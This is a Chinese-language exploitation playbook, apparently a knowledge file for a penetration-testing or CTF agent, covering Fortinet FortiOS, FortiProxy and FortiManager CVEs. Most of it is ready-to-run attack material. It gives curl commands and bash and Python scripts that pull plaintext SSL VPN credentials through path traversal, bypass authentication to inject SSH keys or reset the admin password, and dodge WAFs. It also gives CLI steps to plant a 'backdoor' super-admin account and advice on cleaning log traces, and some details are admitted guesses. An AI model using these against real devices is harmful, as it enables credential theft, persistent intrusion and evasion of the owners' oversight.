---
title: Fortinet FortiOS / FortiProxy 漏洞利用
categories: ["web"]
topics: ["FortiOS SSL VPN 路径遍历", "FortiProxy 认证绕过", "FortiManager 未授权 RCE", "SSL VPN 凭据提取"]
signals: ["fortigate", "fortios", "fortiproxy", "fortimanager", "ssl-vpn"]
load_when: 目标出现 FortiGate 登录页、/remote/login、/api/v1/ 端点或 SSL VPN 门户（含 FortiManager 管理面）时加载
---

# Fortinet FortiOS / FortiProxy 漏洞利用

> **适用版本**：FortiOS 5.x – 7.4（CVE-2018-13379 影响 5.4.6–5.6.3/6.0.0–6.0.4）；FortiProxy 1.0–7.0（CVE-2022-40684 与 CVE-2023-27997 各有区间）；FortiManager 6.x–7.x（CVE-2024-47575）
> **最后更新**：2026-12-06
> **覆盖**：CVE-2018-13379 SSL VPN 路径遍历读 session、CVE-2022-40684 认证绕过、CVE-2023-27997、CVE-2024-47575（FortiManager）、指纹、凭据提取与横向
> **参考**：Fortinet PSIRT 公告、NVD、公开 PoC 与分析文章（详见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：登录页含 `FortiGate` / `FortiProxy` / `FortiManager`，静态资源路径 `/css/legacy/`、`/js/login.js`，Cookie `SVPNCOOKIE`（SSL VPN 会话），响应头常缺 `Server`（FortiGate 默认隐藏）。

5 分钟命令清单（bash）：

```bash
# 1. 指纹
curl -sk https://TARGET/remote/login | head -30
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/remote/login
curl -sk https://TARGET/api/v1/ | head -5
# 2. CVE-2018-13379 特征路径（未认证）
curl -sk 'https://TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websessions'
# 3. CVE-2022-40684（认证绕过改管理员配置）
curl -sk -o /dev/null -w '%{http_code}\n' -X PUT https://TARGET/api/v2/cmdb/system/admin/admin \
  -H 'Forwarded: for="127.0.0.1";by="127.0.0.1"' -H 'Content-Type: application/json' -d '{}'
# 4. FortiManager 端口
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET:10443/pgui/ 2>/dev/null || true
```

| 现象 | 推断 |
| --- | --- |
| `/remote/fgt_lang?lang=/../..` 返回 `V2FortiGate` 或 `[sslvpn_websessions]` 文本 | CVE-2018-13379 可读，可提取明文凭据 |
| `/remote/login` 200 且页面含 `FortiGate` | SSL VPN 门户，优先试 13379 与会话相关 CVE |
| `/api/v2/cmdb/system/admin/admin` 对 PUT 返回 200/500 而非 401 | CVE-2022-40684 认证绕过有效 |
| 管理口 10443/8443 开放且返回 FortiManager 登录 | 试 CVE-2024-47575（仅 FortiManager 注册端口 541） |
| 响应含 `FortiWeb` 字样 | 产品不符，转向 FortiWeb 专区 |

## 核心知识点

### CVE-2018-13379：/remote/fgt_lang 路径遍历
`/remote/fgt_lang?lang=` 参数直接拼接进文件路径，未做归一化。利用目标文件 `/dev/cmdb/sslvpn_websessions` 是 SSL VPN 会话数据库，**明文**存储用户名与口令（`LIST|0|user|pass|host` 格式）。这是最经典的 FortiGate 零认证凭据泄露。

关键细节：
- 需要充分 `../` 与斜杠绕过（常见 PoC 用 `/../../../..//////////dev/cmdb/sslvpn_websessions`）
- 该端点未认证可访问，返回 `Content-Type: text/plain`
- 泄出的用户名/口令可直接用于 SSL VPN 登录，常与域账号同源 → 横向到 AD

### CVE-2022-40684：认证绕过（Forwarded 头）
`/api/v2/*` 与 `/api/v1/*` 管理接口在认证检查时信任 `Forwarded` 头（还有 `X-Forwarded-For`），将请求误判为本地回环。效果：
- 无需凭据 `GET /api/v2/cmdb/system/admin` 列管理员
- `PUT /api/v2/cmdb/system/admin/admin` 设置 `trusthost`/`ssh-public-key`/`password`，直接新增管理员或注入 SSH 公钥
- 影响 FortiOS 7.0.0–7.0.6、7.2.0–7.2.1 与 FortiProxy 2.0.x、7.0.x、FortiSwitchManager

### CVE-2023-27997：SSL VPN 堆溢出
`/remote/` 路径下 SSL VPN 组件对 `encode`/`zlib` 层处理越界，可未授权 RCE。影响 FortiOS 6.0.x、6.2.x、6.4.x、7.0.x、7.2.x 的特定 build。公开利用成熟度低于 13379/40684，多以崩溃（DoS）验证存在性，RCE 需精细堆布局（**需实测**）。

### CVE-2024-47575（FortiManager "FortiJump"）：未授权 RCE
FortiManager 的 FGFM 协议（TCP 541）设备注册流程缺少认证，攻击者可注册伪设备获得管理通道，进而下发脚本/配置到被管 FortiGate。影响 FortiManager 7.0.x–7.6.x 与 FortiAnalyzer 部分版本。特征：541 端口可达、`/pgui/` 管理页存在。利用多为 `fgfm` 协议伪造注册包（PoC 有限，**仅推测**细节）。

### 指纹与端点清单
- `/remote/login`、`/remote/logincheck`（登录 POST）、`/remote/fgt_lang`（语言文件，13379 入口）
- `/api/v1/`（新 API 探活）、`/api/v2/cmdb/`、`/api/v2/monitor/`
- `/proxy/`（FortiProxy 特有）、`/ssl-vpn/` 门户
- Cookie `SVPNCOOKIE`、`LASTHOST`；登出 `/remote/logout`
- 版本获取：登录页 `?redir=%2F` 响应含 build 号；认证接口 `/api/v2/monitor/system/status` 需凭据

### 凭据与会话落盘
- `sslvpn_websessions`：SSL VPN 保存的账号口令（131 CVE 目标）
- `/dev/cmdb/` 下其他 cmdb 文件可被同一遍历读取（如 `firewall_policy`、`system_admin`）
- 配置备份 `system config backup` 生成的 `.conf` 含加密口令 + 私钥
- FortiManager 侧：`/var/fmg/...` 与 `dvmdb` 数据库存被管设备凭据

## 攻击链与解题流程

### Step 1：识别产品形态（FortiGate / FortiProxy / FortiManager）
**目的**：三条 CVE 路线互斥，先定位产品。
**命令**：
```bash
curl -sk https://TARGET/remote/login | grep -Eio 'fortigate|fortiproxy|fortimanager|fortiweb'
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/proxy/
nmap -Pn -p443,10443,8443,541 TARGET
```
**前提**：网络可达。
**失败分支**：全 404 → 试 HTTP、试非标端口、试 `/remote/login?lang=en`。

### Step 2：CVE-2018-13379 读取会话库
**目的**：零认证拿明文账号。
**命令**：
```bash
curl -sk 'https://TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websessions'
# 变体（斜杠数量不同）
curl -sk 'https://TARGET/remote/fgt_lang?lang=/../../../../..///dev/cmdb/sslvpn_websessions'
```
**前提**：FortiOS 在 5.4.6–6.0.4 区间且未打补丁。
**失败分支**：返回语言 JSON 或 400 → 调 `../` 数量与斜杠；被 WAF 拦 → 改 POST、加 `Accept-Language`。

### Step 3：CVE-2022-40684 加管理员
**目的**：拿管理面完全控制权。
**命令**：
```bash
# 列管理员（验证绕过）
curl -sk 'https://TARGET/api/v2/cmdb/system/admin' \
  -H 'Forwarded: for="127.0.0.1";by="127.0.0.1"' -H 'User-Agent: Report Runner'
# 注入 SSH 公钥
curl -sk -X PUT 'https://TARGET/api/v2/cmdb/system/admin/admin' \
  -H 'Forwarded: for="127.0.0.1";by="127.0.0.1"' -H 'Content-Type: application/json' \
  -d '{"ssh-public-key1":"\"ssh-rsa AAAA... user@x\""}'
# 或改密码
curl -sk -X PUT 'https://TARGET/api/v2/cmdb/system/admin/admin' \
  -H 'Forwarded: for="[127.0.0.1]";by="[127.0.0.1]"' -H 'Content-Type: application/json' \
  -d '{"password":"P@ssw0rd!"}'
```
**前提**：7.0.0–7.0.6 / 7.2.0–7.2.1，HTTP 管理面可访问。
**失败分支**：401 → 换 `X-Forwarded-For: 127.0.0.1`、`Forwarded: for=127.0.0.1` 无引号；仍 401 → 目标已补丁，转 13379 或 27997。

### Step 4：凭据复用与横向
**目的**：从 VPN 账号扩到内网/设备本身。
**命令**：
```bash
# SSL VPN 登录拿 SVPNCOOKIE
curl -sk -c jar -X POST 'https://TARGET/remote/logincheck' \
  -d 'username=U&credential=P&realm=&ajax=1'
# 校验会话
curl -sk -b jar 'https://TARGET/remote/portal' | head
# 若有 SSH 公钥注入，直接登设备
ssh -i key admin@TARGET
```
**前提**：已有明文凭据或管理员注入成功。
**失败分支**：`ajax=1` 返回 `ret=0` 但无 Cookie → 需先 GET 拿 `SVPNCOOKIE` 初始值；账号被锁 → 低频尝试，注意 `sslvpn login-limit`。

### Step 5：设备内提权与持久化
**目的**：从 `admin` 到配置全读、留后门。
**命令**：
```bash
# 设备内（CLI）
config system admin
  edit backdoor
    set password ENC ...
    set accprofile super_admin
  next
end
# 读配置（含加密口令，可离线解或直接改）
show full-configuration
# 抓 SSL VPN 会话中的用户
diagnose vpn ssl list
```
**前提**：已获 CLI/API 管理权限。
**失败分支**：受限 profile 无 `super_admin` → 用 40684 直接改现有 admin 的 profile；配置导出被禁 → 走 `execute backup config tftp`。

## 常见变体与绕过

- **13379 路径变体**：`////` 数量、`%2e%2e%2f` 编码、`lang=` 后接绝对路径 `/dev/cmdb/...`、大小写 `FGT_LANG`
- **40684 头变体**：`Forwarded: for="127.0.0.1"`、`X-Forwarded-For: 127.0.0.1`、`X-Real-IP`、IPv6 `[::1]`；部分版本要求 `User-Agent: Report Runner`
- **方法绕过**：PUT 被拦改 `POST` + `X-HTTP-Method-Override: PUT`
- **FortiProxy 差异**：`/proxy/` 前缀下同样有 `/remote/fgt_lang`，但文件路径不同（`/dev/cmdb/` → `/var/cmdb/`），**需实测**
- **WAF/IPS 绕过**：把 `../` 拆成 `..%c0%af`（Unicode，通常无效）、分块传输、HTTP/1.0 不带 Host
- **27997 触发方式**：`/remote/` 下构造超长 `encode` 参数；先用 `curl --data-binary @big.bin` 观察 500/连接重置判断脆弱性（仅推测）

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | ≥7.68 | 手工验证与利用 |
| nmap | ≥7.90 | 端口/服务识别（541、10443） |
| nuclei | ≥3.0 | CVE 模板批量验证 |
| python3 | ≥3.8 | 批量遍历与凭据解析 |
| ssh-keygen | 任意 | 40684 公钥注入 |

### 模板 1：13379 批量提取与解析
```bash
#!/usr/bin/env bash
# usage: ./f13379.sh https://TARGET
T="$1"
RAW=$(curl -sk "$T/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websessions")
echo "$RAW" | head -50
echo "---- parsed ----"
echo "$RAW" | awk -F'|' '/^LIST\|/{print $3":"$4"@"$5}'
```

### 模板 2：40684 公钥注入 + 验证
```python
#!/usr/bin/env python3
import sys, json, requests, urllib3
urllib3.disable_warnings()
T = sys.argv[1]; KEY = sys.argv[2]
H = {"Forwarded": 'for="127.0.0.1";by="127.0.0.1"',
     "User-Agent": "Report Runner", "Content-Type": "application/json"}
s = requests.Session(); s.verify = False
r = s.get(T + "/api/v2/cmdb/system/admin", headers=H, timeout=10)
print("[*] status:", r.status_code, "len:", len(r.content))
if r.status_code == 200:
    print("[+] bypass works")
    body = {"ssh-public-key1": json.dumps(KEY)}
    r2 = s.put(T + "/api/v2/cmdb/system/admin/admin", headers=H,
               data=json.dumps(body), timeout=10)
    print("[*] inject:", r2.status_code, r2.text[:300])
else:
    print("[-] 401/403: 尝试 X-Forwarded-For 变体")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| `../` 数量不足 | 返回语言 JSON 而非 session 文本 | 逐级加 `../`（4–6 组）+ `////` 填充，比较响应体长度 |
| 用浏览器访问 13379 | 浏览器自动归一化路径，看不到泄露 | 必须 `curl --path-as-is` 或原始报文 |
| 40684 用对路径但错方法 | GET 200 但 PUT 401 | 先 GET 验证绕过，再 PUT；PUT 要求 `Content-Type: application/json` |
| 混淆 FortiGate 与 FortiManager | 541 端口扫不到就放弃 | 541 是 FGFM；10443 是 FGM GUI，分开探测 |
| 忽略 `SVPNCOOKIE` 需要两步 | 直接 POST 拿不到 Cookie | 先 GET `/remote/login` 取初始 Cookie，再 POST `/remote/logincheck` |
| 认为 13379 泄露即 RCE | 拿到账号但无管理权 | 账号仅 SSL VPN 权限，需再找提权或复用同口令的管理面 |

## 进阶方向

- **FortiManager FGFM 协议逆向**：注册包结构、证书校验缺失点，构造伪设备下发 `script` 到被管 FortiGate（**仅推测**）
- **配置解密**：`ENC` 前缀口令的 key 派生（设备序列号 + 硬编码 salt），离线解 `show full-configuration` 导出
- **CVE-2023-27997 复现**：自建 FortiOS VM，用 `encode` 参数 fuzz 定位崩溃点，评估可控性
- **SSL VPN 门户后利用**：`/remote/portal` 的书签与 RDP 代理可作内网跳板
- **检测对抗**：13379 请求在 `sslvpn` 日志留 `fgt_lang` 痕迹，注意清理；管理面操作会写 `event log`

## 参考来源

1. Fortinet PSIRT FG-IR-18-384（CVE-2018-13379）— https://www.fortiguard.com/psirt/FG-IR-18-384（访问于 2026-12-06）
2. Fortinet PSIRT FG-IR-22-398（CVE-2022-40684）— https://www.fortiguard.com/psirt/FG-IR-22-398（访问于 2026-12-06）
3. NVD CVE-2022-40684 — https://nvd.nist.gov/vuln/detail/CVE-2022-40684（访问于 2026-12-06）
4. NVD CVE-2018-13379 — https://nvd.nist.gov/vuln/detail/CVE-2018-13379（访问于 2026-12-06）
5. Fortinet PSIRT FG-IR-23-097（CVE-2023-27997）— https://www.fortiguard.com/psirt/FG-IR-23-097（访问于 2026-12-06）
6. Fortinet PSIRT FG-IR-24-423（CVE-2024-47575）— https://www.fortiguard.com/psirt/FG-IR-24-423（访问于 2026-12-06）
7. CISA 关于 Fortinet 漏洞的公告 — https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a（访问于 2026-12-06）
8. Project Discovery nuclei 模板库 — https://github.com/projectdiscovery/nuclei-templates（访问于 2026-12-06）
9. FortiOS 管理 API 文档 — https://docs.fortinet.com/document/fortigate/7.4.0/administration-guide（访问于 2026-12-06）
